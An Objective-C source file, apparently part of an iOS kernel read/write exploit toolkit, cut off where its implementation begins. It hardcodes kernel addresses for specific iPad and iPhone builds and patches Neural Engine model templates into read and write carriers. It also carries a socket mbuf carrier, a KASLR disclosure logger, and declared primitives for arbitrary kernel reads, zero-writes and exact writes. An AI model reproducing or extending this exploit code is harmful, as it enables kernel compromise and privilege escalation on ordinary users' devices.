#import "krw_internal.h"

#import "kaslr_slide.h"
#import "grabkernel.h"
#import "hwx_layout.h"
#import "libkrw_conformance.h"
#import "transport.h"
#import "target_profile.h"

#import <CommonCrypto/CommonDigest.h>
#import <errno.h>
#import <fcntl.h>
#import <limits.h>
#import <mach/mach.h>
#import <mach/mach_host.h>
#import <mach/mach_time.h>
#import <sys/socket.h>
#import <sys/mman.h>
#import <sys/sysctl.h>
#import <sys/time.h>
#import <stdlib.h>
#import <string.h>
#import <unistd.h>

static NSString *const KRWErrorDomain = @"com.0xjohnny.krw";

static const uint64_t kScratchChildAOffset = 0x800ULL;
static const uint64_t kScratchChildBOffset = 0xa00ULL;
static const uint64_t kScratchAuxOffset = 0xc00ULL;
static const uint64_t kReadAuxLinkOffset = 0x2748ULL;
static const uint64_t kReadEnvelopeOffset = 0x2750ULL;
static const uint64_t kZeroRedirectProcedureOffset = 0x2500ULL;
static const uint64_t kZeroRedirectVectorOffset = 0x2620ULL;
static const uint64_t kZeroRedirectDescriptorOffset = 0x2640ULL;
static const uint64_t kExactFakeProcedureOffset = 0x2b38ULL;
static const uint64_t kExactFakeContextOffset = 0x2d30ULL;
static const uint64_t kExactStateVectorOffset = 0x2e10ULL;
static const uint64_t kExactStateVectorEndOffset = 0x2e60ULL;
static const uint64_t kExactStateOffset = 0x700ULL;
static const NSUInteger kExactStateCount = 9;
static const NSUInteger kExactStateRecordCount = kExactStateCount;
static const uint64_t kExactStateStride = 0x10ULL;
static const uint64_t kExactDescriptorVectorOffset = 0x2748ULL;
static const NSUInteger kExactBindVectorCapacity = 2;
static const uint64_t kExactBindSentinelVectorOffset = 0x2880ULL;
static const uint64_t kExactBindSentinelDescriptorOffset = 0x28a0ULL;
static const uint64_t kExactBindSentinelMetadataOffset = 0x2920ULL;
static const uint64_t kExactDescriptorOffset = 0x2e80ULL;
static const uint64_t kExactMetadataVectorOffset = 0x2ef8ULL;
static const uint64_t kExactMetadataOffset = 0x2f00ULL;
static const uint64_t kExactTriplesOffset = 0x2f58ULL;
static const uint64_t kExactLogVectorOffset = 0x2980ULL;
static const uint64_t kExactLogBufferOffset = 0x29d0ULL;
static const uint64_t kExactLogRecordSize = 0x30ULL;
static const uint64_t kExactScratchEndOffset = 0x2fe8ULL;
static const uint64_t kKernelDataProofOffset = 0x2810ULL;
static const uint64_t kKernelDataProofSpan = 0x40ULL;
static const uint64_t kKernelPageSize = 0x4000ULL;
static const NSUInteger kHostVMInfo64PrimeCalls = 16;
static volatile int gKRWZeroRelayKeepalive;
static const NSUInteger kBulkReadWindowLimit = 262144;
static const NSUInteger kBulkReadPollLimit = 524288;
static const uint64_t kBulkReadSessionLimitMilliseconds =
    30ULL * 60ULL * 1000ULL;
static const size_t kObservedWriteBufferLimit = 1U << 20;

static const NSUInteger kH18ZeroDescriptorOffsets[2] = {0x4f40, 0x6064};
static const NSUInteger kH18ZeroRedirectLowMapOffsets[2] = {
    0x4204, 0x5328,
};
static const NSUInteger kH18ZeroRedirectHighMapOffsets[2] = {
    0x40d0, 0x51f4,
};
static const NSUInteger kMaxWriteValueLowOffsets[3] = {
    0x6aa8, 0x5cc8, 0x4ca0,
};

// _Static_assert(sizeof(vm_statistics64_data_t) == 0x1a0,
//     "24B156 HOST_VM_INFO64 layout changed");
// _Static_assert(HOST_VM_INFO64_COUNT == 0x68,
//     "24B156 HOST_VM_INFO64 count changed");
_Static_assert(HOST_EXTMOD_INFO64_COUNT == 0x0c,
               "HOST_EXTMOD_INFO64 count changed");

static BOOL IsCanonicalKernelAddress(uint64_t address) {
    uint64_t normalized = address | 0x0f00000000000000ULL;
    return (normalized & 0xffff800000000000ULL) ==
        0xffff800000000000ULL;
}

static uint64_t SocketPreflightPointer(uint64_t raw) {
    const uint64_t mask = UINT64_C(0x7fffffffff);
    uint64_t value = raw & mask;
    return (value & UINT64_C(0x4000000000)) ? value | ~mask : value;
}

static BOOL IsSocketPreflightPointer(uint64_t value) {
    return value != 0 &&
        (value & UINT64_C(0xffffff8000000000)) ==
            UINT64_C(0xffffff8000000000);
}

static uint32_t SocketPIDHash(uint32_t pid) {
    pid ^= pid >> 16;
    pid *= UINT32_C(0x7feb352d);
    pid ^= pid >> 15;
    pid *= UINT32_C(0x846ca68b);
    pid ^= pid >> 16;
    return pid;
}

typedef struct {
    uint64_t next;
    uint64_t nextPacket;
    uint64_t data;
    int32_t length;
    uint16_t type;
    uint16_t flags;
    uint64_t extentData;
    uint64_t extentFree;
    uint32_t extentSize;
    uint32_t extentPadding;
    uint64_t extentArgument;
    uint64_t extentReference;
} KRWSocketMessageHeader;
_Static_assert(sizeof(KRWSocketMessageHeader) == 0x48,
               "socket message header size");
_Static_assert(offsetof(KRWSocketMessageHeader, data) == 0x10,
               "socket message data offset");
_Static_assert(offsetof(KRWSocketMessageHeader, extentReference) == 0x40,
               "socket message reference offset");

typedef struct {
    uint64_t physicalStart;
    uint64_t virtualStart;
    uint64_t pageCount;
    BOOL boundsLoaded;
    BOOL virtualLoaded;
} KRWPAPTRange;

typedef struct {
    const char *profileIdentifier;
    uint64_t pidHashDescriptor;
    uint64_t apertureCountPointer;
    uint64_t apertureTablePointer;
    uint64_t socketDebug;
} KRWSocketTarget;

static const KRWSocketTarget kSocketTargets[] = {
    {"ipad16,1-24B156", 0xfffffff00b4642e8ULL,
     0xfffffff007d9b8c8ULL, 0xfffffff007d9b8d0ULL,
     0xfffffff00b424478ULL},
    {"iphone12,8-24B156", 0xfffffff00acff058ULL,
     0xfffffff007c631b8ULL, 0xfffffff007c631c0ULL,
     0xfffffff00acc0038ULL},
};

static const KRWSocketTarget *SocketTargetForProfile(
    const KRWTargetProfile *profile) {
    if (!profile) return NULL;
    for (size_t index = 0; index < sizeof(kSocketTargets) /
         sizeof(kSocketTargets[0]); ++index) {
        if (strcmp(profile->identifier,
                   kSocketTargets[index].profileIdentifier) == 0)
            return &kSocketTargets[index];
    }
    return NULL;
}

static NSString *Hex64(uint64_t value) {
    return [NSString stringWithFormat:@"0x%016llx", value];
}

static BOOL UsesComposedExactWrite(const KRWTargetProfile *profile) {
    return profile &&
        (profile->capabilities & KRWCapabilityTransientZeroWrite) != 0;
}

static NSString *ComposedExactWriteRoute(const KRWTargetProfile *profile) {
    return profile && profile->zeroMapCount == 2 ?
        @"h18_zero_max" : @"h12_zero_max";
}

static uint64_t ElapsedMilliseconds(uint64_t startTicks) {
    if (!startTicks) return 0;
    static mach_timebase_info_data_t timebase;
    static dispatch_once_t onceToken;
    dispatch_once(&onceToken, ^{
        mach_timebase_info(&timebase);
    });
    uint64_t elapsedTicks = mach_absolute_time() - startTicks;
    __uint128_t nanoseconds = (__uint128_t)elapsedTicks * timebase.numer /
        timebase.denom;
    return (uint64_t)(nanoseconds / 1000000ULL);
}

static NSString *Timestamp(void) {
    static NSISO8601DateFormatter *formatter;
    static dispatch_once_t onceToken;
    dispatch_once(&onceToken, ^{
        formatter = [NSISO8601DateFormatter new];
        formatter.formatOptions = NSISO8601DateFormatWithInternetDateTime |
                                  NSISO8601DateFormatWithFractionalSeconds;
        formatter.timeZone = NSTimeZone.localTimeZone;
    });
    return [formatter stringFromDate:NSDate.date];
}

static void FsyncParentDirectory(NSURL *url) {
    NSURL *parent = [url URLByDeletingLastPathComponent];
    int fd = open(parent.fileSystemRepresentation, O_RDONLY);
    if (fd >= 0) {
        fsync(fd);
        fcntl(fd, F_FULLFSYNC, 0);
        close(fd);
    }
}

static BOOL DurableSyncFD(int fd) {
    if (fsync(fd) != 0) return NO;
    if (fcntl(fd, F_FULLFSYNC, 0) == 0) return YES;
    return errno == EINVAL || errno == ENOTSUP;
}

static BOOL DurableResetFile(NSURL *url) {
    int fd = open(url.fileSystemRepresentation,
                  O_WRONLY | O_CREAT | O_TRUNC, 0600);
    if (fd < 0) return NO;
    BOOL ok = DurableSyncFD(fd);
    close(fd);
    FsyncParentDirectory(url);
    return ok;
}

static BOOL DurableAppendLine(NSURL *url, NSString *line) {
    NSData *data = [line dataUsingEncoding:NSUTF8StringEncoding];
    if (!data) return NO;
    int fd = open(url.fileSystemRepresentation,
                  O_WRONLY | O_CREAT | O_APPEND, 0600);
    if (fd < 0) return NO;
    const uint8_t *cursor = data.bytes;
    size_t remaining = data.length;
    BOOL ok = YES;
    while (remaining != 0) {
        ssize_t written = write(fd, cursor, remaining);
        if (written < 0 && errno == EINTR) continue;
        if (written <= 0) {
            ok = NO;
            break;
        }
        cursor += written;
        remaining -= (size_t)written;
    }
    if (ok) ok = DurableSyncFD(fd);
    close(fd);
    FsyncParentDirectory(url);
    return ok;
}

static BOOL DurableWriteData(NSURL *url, NSData *data) {
    if (!data) return NO;
    int fd = open(url.fileSystemRepresentation,
                  O_WRONLY | O_CREAT | O_TRUNC, 0600);
    if (fd < 0) return NO;
    const uint8_t *cursor = data.bytes;
    size_t remaining = data.length;
    BOOL ok = YES;
    while (remaining != 0) {
        ssize_t written = write(fd, cursor, remaining);
        if (written < 0 && errno == EINTR) continue;
        if (written <= 0) {
            ok = NO;
            break;
        }
        cursor += written;
        remaining -= (size_t)written;
    }
    if (ok) ok = DurableSyncFD(fd);
    close(fd);
    FsyncParentDirectory(url);
    return ok;
}

static NSString *SHA256(NSData *data) {
    if (!data || data.length > UINT32_MAX) return @"";
    unsigned char digest[CC_SHA256_DIGEST_LENGTH];
    CC_SHA256(data.bytes, (CC_LONG)data.length, digest);
    NSMutableString *hex = [NSMutableString stringWithCapacity:64];
    for (NSUInteger i = 0; i < sizeof(digest); ++i) {
        [hex appendFormat:@"%02x", digest[i]];
    }
    return hex;
}

static NSString *SysctlString(const char *name) {
    size_t size = 0;
    if (sysctlbyname(name, NULL, &size, NULL, 0) != 0 || size == 0) return nil;
    NSMutableData *data = [NSMutableData dataWithLength:size];
    if (sysctlbyname(name, data.mutableBytes, &size, NULL, 0) != 0) return nil;
    const uint8_t *bytes = data.bytes;
    while (size && bytes[size - 1] == 0) --size;
    return [[NSString alloc] initWithBytes:bytes length:size
                                  encoding:NSUTF8StringEncoding];
}

static NSData *HostVMInfo64Copy(NSUInteger calls,
                                kern_return_t *lastReturn,
                                mach_msg_type_number_t *lastCount) {
    if (calls == 0) calls = 1;
    vm_statistics64_data_t stats = {0};
    kern_return_t kr = KERN_FAILURE;
    mach_msg_type_number_t count = 0;
    for (NSUInteger i = 0; i < calls; ++i) {
        memset(&stats, 0, sizeof(stats));
        count = HOST_VM_INFO64_COUNT;
        kr = host_statistics64(mach_host_self(), HOST_VM_INFO64,
                               (host_info64_t)&stats, &count);
        if (kr != KERN_SUCCESS || count != HOST_VM_INFO64_COUNT) break;
    }
    if (lastReturn) *lastReturn = kr;
    if (lastCount) *lastCount = count;
    if (kr != KERN_SUCCESS || count != HOST_VM_INFO64_COUNT) return nil;
    return [NSData dataWithBytes:&stats length:sizeof(stats)];
}

static kern_return_t HostStatisticsFill(host_flavor_t flavor,
                                        mach_msg_type_number_t expectedCount,
                                        NSUInteger calls,
                                        uint32_t *out,
                                        mach_msg_type_number_t *lastCount) {
    if (expectedCount == 0 || expectedCount > HOST_VM_INFO64_COUNT) {
        return KERN_FAILURE;
    }
    if (calls == 0) calls = 1;
    kern_return_t kr = KERN_FAILURE;
    mach_msg_type_number_t count = 0;
    for (NSUInteger i = 0; i < calls; ++i) {
        memset(out, 0, (size_t)expectedCount * sizeof(uint32_t));
        count = expectedCount;
        kr = host_statistics64(mach_host_self(), flavor,
                               (host_info64_t)out, &count);
        if (kr != KERN_SUCCESS || count != expectedCount) break;
    }
    if (lastCount) *lastCount = count;
    return kr;
}

static NSData *HostStatisticsCacheCopy(host_flavor_t flavor,
                                       mach_msg_type_number_t expectedCount,
                                       NSUInteger calls,
                                       kern_return_t *lastReturn,
                                       mach_msg_type_number_t *lastCount) {
    if (expectedCount == 0 || expectedCount > HOST_VM_INFO64_COUNT) return nil;
    uint32_t words[HOST_VM_INFO64_COUNT] = {0};
    mach_msg_type_number_t count = 0;
    kern_return_t kr = HostStatisticsFill(flavor, expectedCount, calls, words,
                                          &count);
    if (lastReturn) *lastReturn = kr;
    if (lastCount) *lastCount = count;
    if (kr != KERN_SUCCESS || count != expectedCount) return nil;
    return [NSData dataWithBytes:words
                         length:(NSUInteger)expectedCount * sizeof(uint32_t)];
}

static NSString *CanonicalUUIDString(NSString *candidate) {
    if (![candidate isKindOfClass:NSString.class] || !candidate.length) return nil;
    NSUUID *uuid = [[NSUUID alloc] initWithUUIDString:candidate];
    return uuid.UUIDString;
}

static NSDictionary<NSString *, id> *CurrentBootBinding(void) {
    NSMutableDictionary<NSString *, id> *binding = [NSMutableDictionary dictionary];
    NSString *deviceSession = CanonicalUUIDString(SysctlString("kern.bootsessionuuid"));
    NSString *hostSession = CanonicalUUIDString(
        NSProcessInfo.processInfo.environment[@"KRW_BOOT_SESSION"]);
    if (deviceSession && hostSession && ![deviceSession isEqualToString:hostSession]) {
        return @{};
    }
    NSString *session = deviceSession ?: hostSession;
    if (session) binding[@"boot_session"] = session;

    struct timeval bootTime = {0};
    size_t size = sizeof(bootTime);
    if (sysctlbyname("kern.boottime", &bootTime, &size, NULL, 0) == 0 &&
        size == sizeof(bootTime) && bootTime.tv_sec > 0) {
        binding[@"boot_time_sec"] = @((long long)bootTime.tv_sec);
        binding[@"boot_time_usec"] = @((int)bootTime.tv_usec);
    }
    return binding;
}

static BOOL BootBindingMatches(NSDictionary<NSString *, id> *cached,
                               NSDictionary<NSString *, id> *current) {
    BOOL matched = NO;
    NSNumber *currentSec = current[@"boot_time_sec"];
    NSNumber *currentUsec = current[@"boot_time_usec"];
    if (currentSec && currentUsec) {
        NSNumber *cachedSec = cached[@"boot_time_sec"];
        NSNumber *cachedUsec = cached[@"boot_time_usec"];
        if (![cachedSec isKindOfClass:NSNumber.class] ||
            ![cachedUsec isKindOfClass:NSNumber.class] ||
            cachedSec.longLongValue != currentSec.longLongValue ||
            cachedUsec.intValue != currentUsec.intValue) {
            return NO;
        }
        matched = YES;
    }
    NSString *currentSession = current[@"boot_session"];
    NSString *cachedSession = cached[@"boot_session"];
    if (currentSession) {
        if (cachedSession && ![cachedSession isEqualToString:currentSession]) return NO;
        if (cachedSession) matched = YES;
    }
    return matched;
}

static BOOL ValidSlideFields(const KRWTargetProfile *profile,
                             uint64_t slide,
                             uint64_t base,
                             uint64_t imageSize) {
    if (!profile) return NO;
    uint64_t expectedBase = 0;
    return !__builtin_add_overflow(profile->staticKernelBase, slide,
                                   &expectedBase) &&
        slide && slide < 0x100000000ULL && !(slide & 0x3fff) &&
        base == expectedBase && imageSize == profile->imageSize;
}

static BOOL ParseUInt64(NSString *text, uint64_t *valueOut) {
    if (![text isKindOfClass:NSString.class] || !text.length) return NO;
    NSString *trimmed = [text stringByTrimmingCharactersInSet:
        NSCharacterSet.whitespaceAndNewlineCharacterSet];
    const char *utf8 = trimmed.UTF8String;
    if (!utf8 || !*utf8) return NO;
    errno = 0;
    char *end = NULL;
    unsigned long long value = strtoull(utf8, &end, 0);
    if (errno || end == utf8 || *end != '\0') return NO;
    if (valueOut) *valueOut = (uint64_t)value;
    return YES;
}

static NSString *ArgumentValue(NSArray<NSString *> *arguments,
                               NSString *prefix) {
    for (NSString *argument in arguments) {
        if ([argument hasPrefix:prefix]) {
            return [argument substringFromIndex:prefix.length];
        }
    }
    return nil;
}

static uint32_t Read32(NSData *data, NSUInteger offset) {
    uint32_t value = 0;
    if (offset <= data.length && sizeof(value) <= data.length - offset) {
        memcpy(&value, (const uint8_t *)data.bytes + offset, sizeof(value));
    }
    return value;
}

static uint64_t Read64(NSData *data, NSUInteger offset) {
    uint64_t value = 0;
    if (offset <= data.length && sizeof(value) <= data.length - offset) {
        memcpy(&value, (const uint8_t *)data.bytes + offset, sizeof(value));
    }
    return value;
}

static BOOL Write32(NSMutableData *data, NSUInteger offset, uint32_t value) {
    if (offset > data.length || sizeof(value) > data.length - offset) return NO;
    memcpy((uint8_t *)data.mutableBytes + offset, &value, sizeof(value));
    return YES;
}

static BOOL Write64(NSMutableData *data, NSUInteger offset, uint64_t value) {
    if (offset > data.length || sizeof(value) > data.length - offset) return NO;
    memcpy((uint8_t *)data.mutableBytes + offset, &value, sizeof(value));
    return YES;
}

static BOOL UsesH12NativeReadCarrier(const KRWTargetProfile *profile) {
    return profile && profile->readTemplate &&
        strcmp(profile->readTemplate, "read_h12_template") == 0;
}

static BOOL H12NativeReadCarrierMatchesProfile(
    NSData *source,
    const KRWTargetProfile *profile,
    const KRWHWXNativeReadLayout *layout) {
    if (!profile || !layout || !layout->vectorCapacityRecords) return NO;
    const uint32_t expectedPlanes[KRWHWXNativeReadMapCount] = {
        profile->readSinkLowPlane, 251,
        profile->readSinkHighPlane, 252,
    };
    uint32_t groupSymbol = 0;
    for (NSUInteger index = 0;
         index < KRWHWXNativeReadMapCount; ++index) {
        NSUInteger map = layout->mapFileOffsets[index];
        if (map > source.length || 0xdc > source.length - map) return NO;
        uint32_t mapType = Read32(source, map + 0x34);
        uint32_t family = mapType >> 16;
        uint32_t mapGroup = Read32(source, map + 0xd8);
        if (Read32(source, map + 0x24) != 4 ||
            (family != 6 && family != 8) ||
            Read32(source, map + 0x64) != expectedPlanes[index] ||
            Read32(source, map + 0x9c) != 0 ||
            Read32(source, map + 0xb8) != 0 ||
            (index && mapGroup != groupSymbol)) {
            return NO;
        }
        groupSymbol = mapGroup;
    }
    return YES;
}

static BOOL PatchH12NativeReadCarrier(NSData *source,
                                      NSMutableData *model,
                                      const KRWTargetProfile *profile,
                                      const KRWHWXNativeReadLayout *layout,
                                      uint64_t relay,
                                      uint64_t context) {
    if (!H12NativeReadCarrierMatchesProfile(source, profile, layout)) {
        return NO;
    }
    uint32_t planes[KRWHWXNativeReadMapCount] = {
        profile->readSinkLowPlane, 251,
        profile->readSinkHighPlane, 252,
    };
    uint32_t assignments[KRWHWXNativeReadMapCount] = {
        (uint32_t)relay,
        (uint32_t)context,
        (uint32_t)(relay >> 32),
        (uint32_t)(context >> 32),
    };
    NSArray<NSString *> *arguments = NSProcessInfo.processInfo.arguments;
    BOOL isolateSink =
        [arguments containsObject:@"--h12-read-isolate=sink"];
    BOOL isolateContext =
        [arguments containsObject:@"--h12-read-isolate=context"];
    if (isolateSink && isolateContext) return NO;
    if (isolateSink) {
        planes[1] = 0;
        planes[3] = 1;
        assignments[1] = 0;
        assignments[3] = 0;
    } else if (isolateContext) {
        planes[0] = 0;
        planes[2] = 1;
        assignments[0] = 0;
        assignments[2] = 0;
    }
    for (NSUInteger index = 0;
         index < KRWHWXNativeReadMapCount; ++index) {
        NSUInteger map = layout->mapFileOffsets[index];
        if (!Write32(model, map + 0x64,
                     planes[index]) ||
            !Write32(model, map + 0x9c,
                     assignments[index])) {
            return NO;
        }
    }
    return YES;
}

static BOOL GenericReadCarrierMatchesProfile(
    NSData *source,
    const KRWTargetProfile *profile,
    const KRWHWXGenericReadLayout *layout) {
    if (!source || !profile || !layout ||
        layout->sourceRunLength < KRWHWXGenericReadPromotedMapCount ||
        !layout->vectorCapacityRecords ||
        layout->commonInputIndex >= layout->vectorCapacityRecords ||
        profile->readSinkLowPlane == UINT32_MAX ||
        profile->readSinkHighPlane != profile->readSinkLowPlane + 1) {
        return NO;
    }

    uint32_t promotedSymbols[KRWHWXGenericReadPromotedMapCount] = {0};
    for (NSUInteger index = 0;
         index < KRWHWXGenericReadPromotedMapCount; ++index) {
        NSUInteger map = layout->promotedMapFileOffsets[index];
        NSUInteger prefixRelocation =
            layout->promotedPrefixRelocationFileOffsets[index];
        NSUInteger groupRelocation =
            layout->promotedGroupRelocationFileOffsets[index];
        if (map > source.length || 0xdc > source.length - map ||
            prefixRelocation > source.length ||
            8 > source.length - prefixRelocation ||
            groupRelocation > source.length ||
            8 > source.length - groupRelocation) {
            return NO;
        }
        uint32_t prefixSymbol = Read32(source, map + 0x58);
        uint32_t groupSymbol = Read32(source, map + 0xd8);
        uint32_t assignment = Read32(source, map + 0x9c);
        if (Read32(source, map + 0x24) != 4 ||
            Read32(source, map + 0x34) != 0x00060001 ||
            prefixSymbol != groupSymbol || assignment == 0 ||
            Read32(source, map + 0xb8) != assignment ||
            Read32(source, prefixRelocation + 4) !=
                (0x0d000000U | prefixSymbol) ||
            Read32(source, groupRelocation + 4) !=
                (0x0d000000U | groupSymbol)) {
            return NO;
        }
        promotedSymbols[index] = groupSymbol;
    }
    if (promotedSymbols[0] == promotedSymbols[1] ||
        promotedSymbols[0] == layout->commonSymbol ||
        promotedSymbols[1] == layout->commonSymbol) {
        return NO;
    }

    const uint32_t expectedTypes[KRWHWXGenericReadCommonMapCount] = {
        0x00080002, 0x00080001,
    };
    uint32_t commonLowPlane = 0;
    for (NSUInteger index = 0;
         index < KRWHWXGenericReadCommonMapCount; ++index) {
        NSUInteger map = layout->commonMapFileOffsets[index];
        if (map > source.length || 0xdc > source.length - map ||
            Read32(source, map + 0x24) != 4 ||
            Read32(source, map + 0x34) != expectedTypes[index] ||
            Read32(source, map + 0x58) != layout->commonSymbol ||
            Read32(source, map + 0xd8) != layout->commonSymbol ||
            Read32(source, map + 0xb8) != 0) {
            return NO;
        }
        uint32_t plane = Read32(source, map + 0x64);
        if (index == 0) {
            commonLowPlane = plane;
        } else if (commonLowPlane == UINT32_MAX ||
                   plane != commonLowPlane + 1) {
            return NO;
        }
    }
    return YES;
}

static BOOL PatchGenericReadCarrier(
    NSData *source,
    NSMutableData *model,
    const KRWTargetProfile *profile,
    const KRWHWXGenericReadLayout *layout,
    uint64_t relay,
    uint64_t context) {
    if (!GenericReadCarrierMatchesProfile(source, profile, layout)) return NO;

    const uint32_t promotedPlanes[KRWHWXGenericReadPromotedMapCount] = {
        profile->readSinkLowPlane, profile->readSinkHighPlane,
    };
    const uint32_t promotedAssignments[KRWHWXGenericReadPromotedMapCount] = {
        (uint32_t)relay, (uint32_t)(relay >> 32),
    };
    for (NSUInteger index = 0;
         index < KRWHWXGenericReadPromotedMapCount; ++index) {
        NSUInteger map = layout->promotedMapFileOffsets[index];
        if (!Write32(model, map + 0x34, 0x00080001) ||
            !Write32(model, map + 0x58, layout->commonSymbol) ||
            !Write32(model, map + 0x64, promotedPlanes[index]) ||
            !Write32(model, map + 0x9c, promotedAssignments[index]) ||
            !Write32(model, map + 0xb8, 0) ||
            !Write32(model, map + 0xd8, layout->commonSymbol) ||
            !Write32(model,
                     layout->promotedPrefixRelocationFileOffsets[index] + 4,
                     0x0d000000U | layout->commonSymbol) ||
            !Write32(model,
                     layout->promotedGroupRelocationFileOffsets[index] + 4,
                     0x0d000000U | layout->commonSymbol)) {
            return NO;
        }
    }

    const uint32_t commonPlanes[KRWHWXGenericReadCommonMapCount] = {251, 252};
    const uint32_t commonAssignments[KRWHWXGenericReadCommonMapCount] = {
        (uint32_t)context, (uint32_t)(context >> 32),
    };
    for (NSUInteger index = 0;
         index < KRWHWXGenericReadCommonMapCount; ++index) {
        NSUInteger map = layout->commonMapFileOffsets[index];
        if (!Write32(model, map + 0x64, commonPlanes[index]) ||
            !Write32(model, map + 0x9c, commonAssignments[index]) ||
            !Write32(model, map + 0xb8, 0)) {
            return NO;
        }
    }
    return YES;
}

static BOOL RelayBytesEqual(NSData *left, NSData *right,
                            size_t expectedSize) {
    return left.length == expectedSize && right.length == expectedSize &&
        [left isEqualToData:right];
}

@interface KRWContext () {
    krw_log_block_t _logger;
    NSMutableArray<NSString *> *_transcript;
    KRWTransport *_transport;
    NSData *_readTemplate;
    NSData *_writeTemplate;
    NSMutableData *_writeModelScratch;
    NSData *_exactWriteTemplate;
    NSData *_zeroTemplate;
    KRWHWXNativeReadLayout _nativeReadLayout;
    KRWHWXGenericReadLayout _genericReadLayout;
    KRWHWXZeroMapLayout _zeroMapLayout;
    BOOL _nativeReadLayoutReady;
    BOOL _genericReadLayoutReady;
    BOOL _zeroMapLayoutReady;
    NSString *_runID;
    const KRWTargetProfile *_profile;
    BOOL _exactScratchReady;
    BOOL _exactDescriptorVectorNeedsRepair;
    BOOL _exactScratchChunkIncomplete;
    NSUInteger _exactScratchFieldLimit;
    NSUInteger _exactScratchNextIndex;
    NSUInteger _maxWriteValueSlotMask;
    NSUInteger _h18ZeroDescriptorTypes[2];
    BOOL _zeroRedirectScratchReady;
    BOOL _readContextReady;
    uint64_t _readContextEnvelope;
    BOOL _bootstrapRestoreOnly;
    BOOL _allowCompletedExactLoad;
    BOOL _readPrimeOnly;
    BOOL _diagnosticReadPoison;
    BOOL _kaslrOnly;
    BOOL _suppressLogging;
    uint64_t _kaslrStartTicks;
    BOOL _bulkReadSessionActive;
    uint64_t _bulkReadControl;
    uint64_t _bulkReadOriginalData;
    uint64_t _bulkReadCurrentData;
    BOOL _bulkReadPointerUncertain;
    uint64_t _bulkReadAckControl;
    uint64_t _bulkReadAckOriginalData;
    uint64_t _bulkReadAckCurrentData;
    BOOL _bulkReadAckPointerUncertain;
    BOOL _bulkReadAckReady;
    NSUInteger _bulkReadWindowCount;
    NSUInteger _bulkReadPointerPollCount;
    NSUInteger _bulkReadValuePollCount;
    uint64_t _bulkReadSessionStartTicks;
    BOOL _bulkReadBufferedLogging;
    BOOL _bootstrapBufferedLogging;
    int _socketCarrierFDs[2];
    void *_socketCarrierPage;
    uint64_t _socketCarrierAlias;
    uint64_t _socketCarrierSocket;
    uint64_t _socketCarrierSavedQueue[6];
    BOOL _socketCarrierActive;
    BOOL _socketCarrierQueueRestored;
    BOOL _socketCarrierANEStopped;
    BOOL _socketCarrierFaulted;
    uint64_t _socketCarrierReadCalls;
    uint64_t _socketCarrierWriteCalls;
}
@property(nonatomic, readwrite) uint64_t slide;
@property(nonatomic, readwrite) uint64_t runtimeKernelBase;
@property(nonatomic, readwrite) uint64_t scratchAddress;
@property(nonatomic, readwrite, getter=isReady) BOOL ready;
@property(nonatomic, readwrite, getter=isStaged) BOOL staged;
@property(nonatomic, readwrite, copy) NSString *lastError;
@property(nonatomic, readonly) uint64_t capabilities;
@property(nonatomic, readonly, copy) NSString *profileIdentifier;
- (void)recordAPIEvent:(NSString *)line;
- (void)emit:(NSString *)line;
- (BOOL)flushTranscriptDurably;
- (BOOL)teardownWithError:(NSError **)error;
- (BOOL)cleanReadAtAddress:(uint64_t)address
                    output:(void *)output
                      size:(size_t)size
                     error:(NSError **)error;
- (BOOL)beginBulkReadSessionWithError:(NSError **)error;
- (BOOL)setBulkReadDataPointer:(uint64_t)value
                    forceExact:(BOOL)forceExact
                         phase:(NSString *)phase
                         error:(NSError **)error;
- (BOOL)copyBulkReadAcknowledgedPointer:(uint64_t *)value
                                  error:(NSError **)error;
- (BOOL)waitForBulkReadDataPointer:(uint64_t)value
                             phase:(NSString *)phase
                             error:(NSError **)error;
- (BOOL)waitForBulkReadValue:(uint64_t)value
                   atAddress:(uint64_t)address
                       phase:(NSString *)phase
                       error:(NSError **)error;
- (void)releaseObservedLoadResult:(nullable KRWModelLoadResult *)result
                            phase:(NSString *)phase;
- (BOOL)bulkReadAtAddress:(uint64_t)address
                   output:(void *)output
                     size:(size_t)size
                    error:(NSError **)error;
- (BOOL)observedWrite64AtAddress:(uint64_t)address
                           value:(uint64_t)value
                           error:(NSError **)error;
- (BOOL)observedWriteBufferAtAddress:(uint64_t)address
                               input:(const void *)input
                                size:(size_t)size
                               error:(NSError **)error;
- (BOOL)runBulkProbeWithError:(NSError **)error;
- (BOOL)endBulkReadSessionWithError:(NSError **)error;
- (BOOL)performBulkReadSessionTeardownWithError:(NSError **)error;
- (BOOL)isBulkReadSessionActive;
- (BOOL)cleanWriteAtAddress:(uint64_t)address
                      input:(const void *)input
                       size:(size_t)size
                      error:(NSError **)error;
- (BOOL)publicReadAtAddress:(uint64_t)address
                     output:(void *)output
                       size:(size_t)size
                      error:(NSError **)error;
- (BOOL)publicWriteAtAddress:(uint64_t)address
                       input:(const void *)input
                        size:(size_t)size
                       error:(NSError **)error;
- (BOOL)zero64AtAddress:(uint64_t)address
             loadResult:(KRWModelLoadResult * _Nullable * _Nullable)loadResult
                  error:(NSError **)error;
- (BOOL)bootstrapWrite64AtAddress:(uint64_t)address
                            value:(uint64_t)value
                            error:(NSError **)error;
- (BOOL)bootstrapWrite64AtAddress:(uint64_t)address
                            value:(uint64_t)value
                   zeroLoadResult:(KRWModelLoadResult * _Nullable * _Nullable)zeroLoadResult
                    maxLoadResult:(KRWModelLoadResult * _Nullable * _Nullable)maxLoadResult
                            error:(NSError **)error;
- (BOOL)write64MaxAtAddress:(uint64_t)address
                       value:(uint64_t)value
                  loadResult:(KRWModelLoadResult * _Nullable * _Nullable)loadResult
                       error:(NSError **)error;
- (BOOL)bootstrapRead64AtAddress:(uint64_t)address
                            value:(uint64_t *)value
                            error:(NSError **)error;
- (BOOL)prepareExactWriteScratchFromIndex:(NSUInteger)startIndex
                                    error:(NSError **)error;
- (BOOL)write64ExactAtAddress:(uint64_t)address
                         value:(uint64_t)value
                         error:(NSError **)error;
- (BOOL)runProofWithError:(NSError **)error;
- (BOOL)runSocketMbufProbeKeepingCarrier:(BOOL)keepCarrier
                                  error:(NSError **)error;
@end

static void KSLideLogToContext(void *opaque, const char *message) {
    if (!opaque || !message || !*message) return;
    @autoreleasepool {
        KRWContext *context = (__bridge KRWContext *)opaque;
        NSString *text = [NSString stringWithUTF8String:message];
        if (!text.length) return;
        for (NSString *line in [text componentsSeparatedByCharactersInSet:
                NSCharacterSet.newlineCharacterSet]) {
            NSString *trimmed = [line stringByTrimmingCharactersInSet:
                NSCharacterSet.whitespaceAndNewlineCharacterSet];
            if (trimmed.length) {
                [context emit:[@"KASLR DISCLOSURE "
                    stringByAppendingString:trimmed]];
            }
        }
    }
}

@implementation KRWContext

#pragma mark - Lifecycle and profile

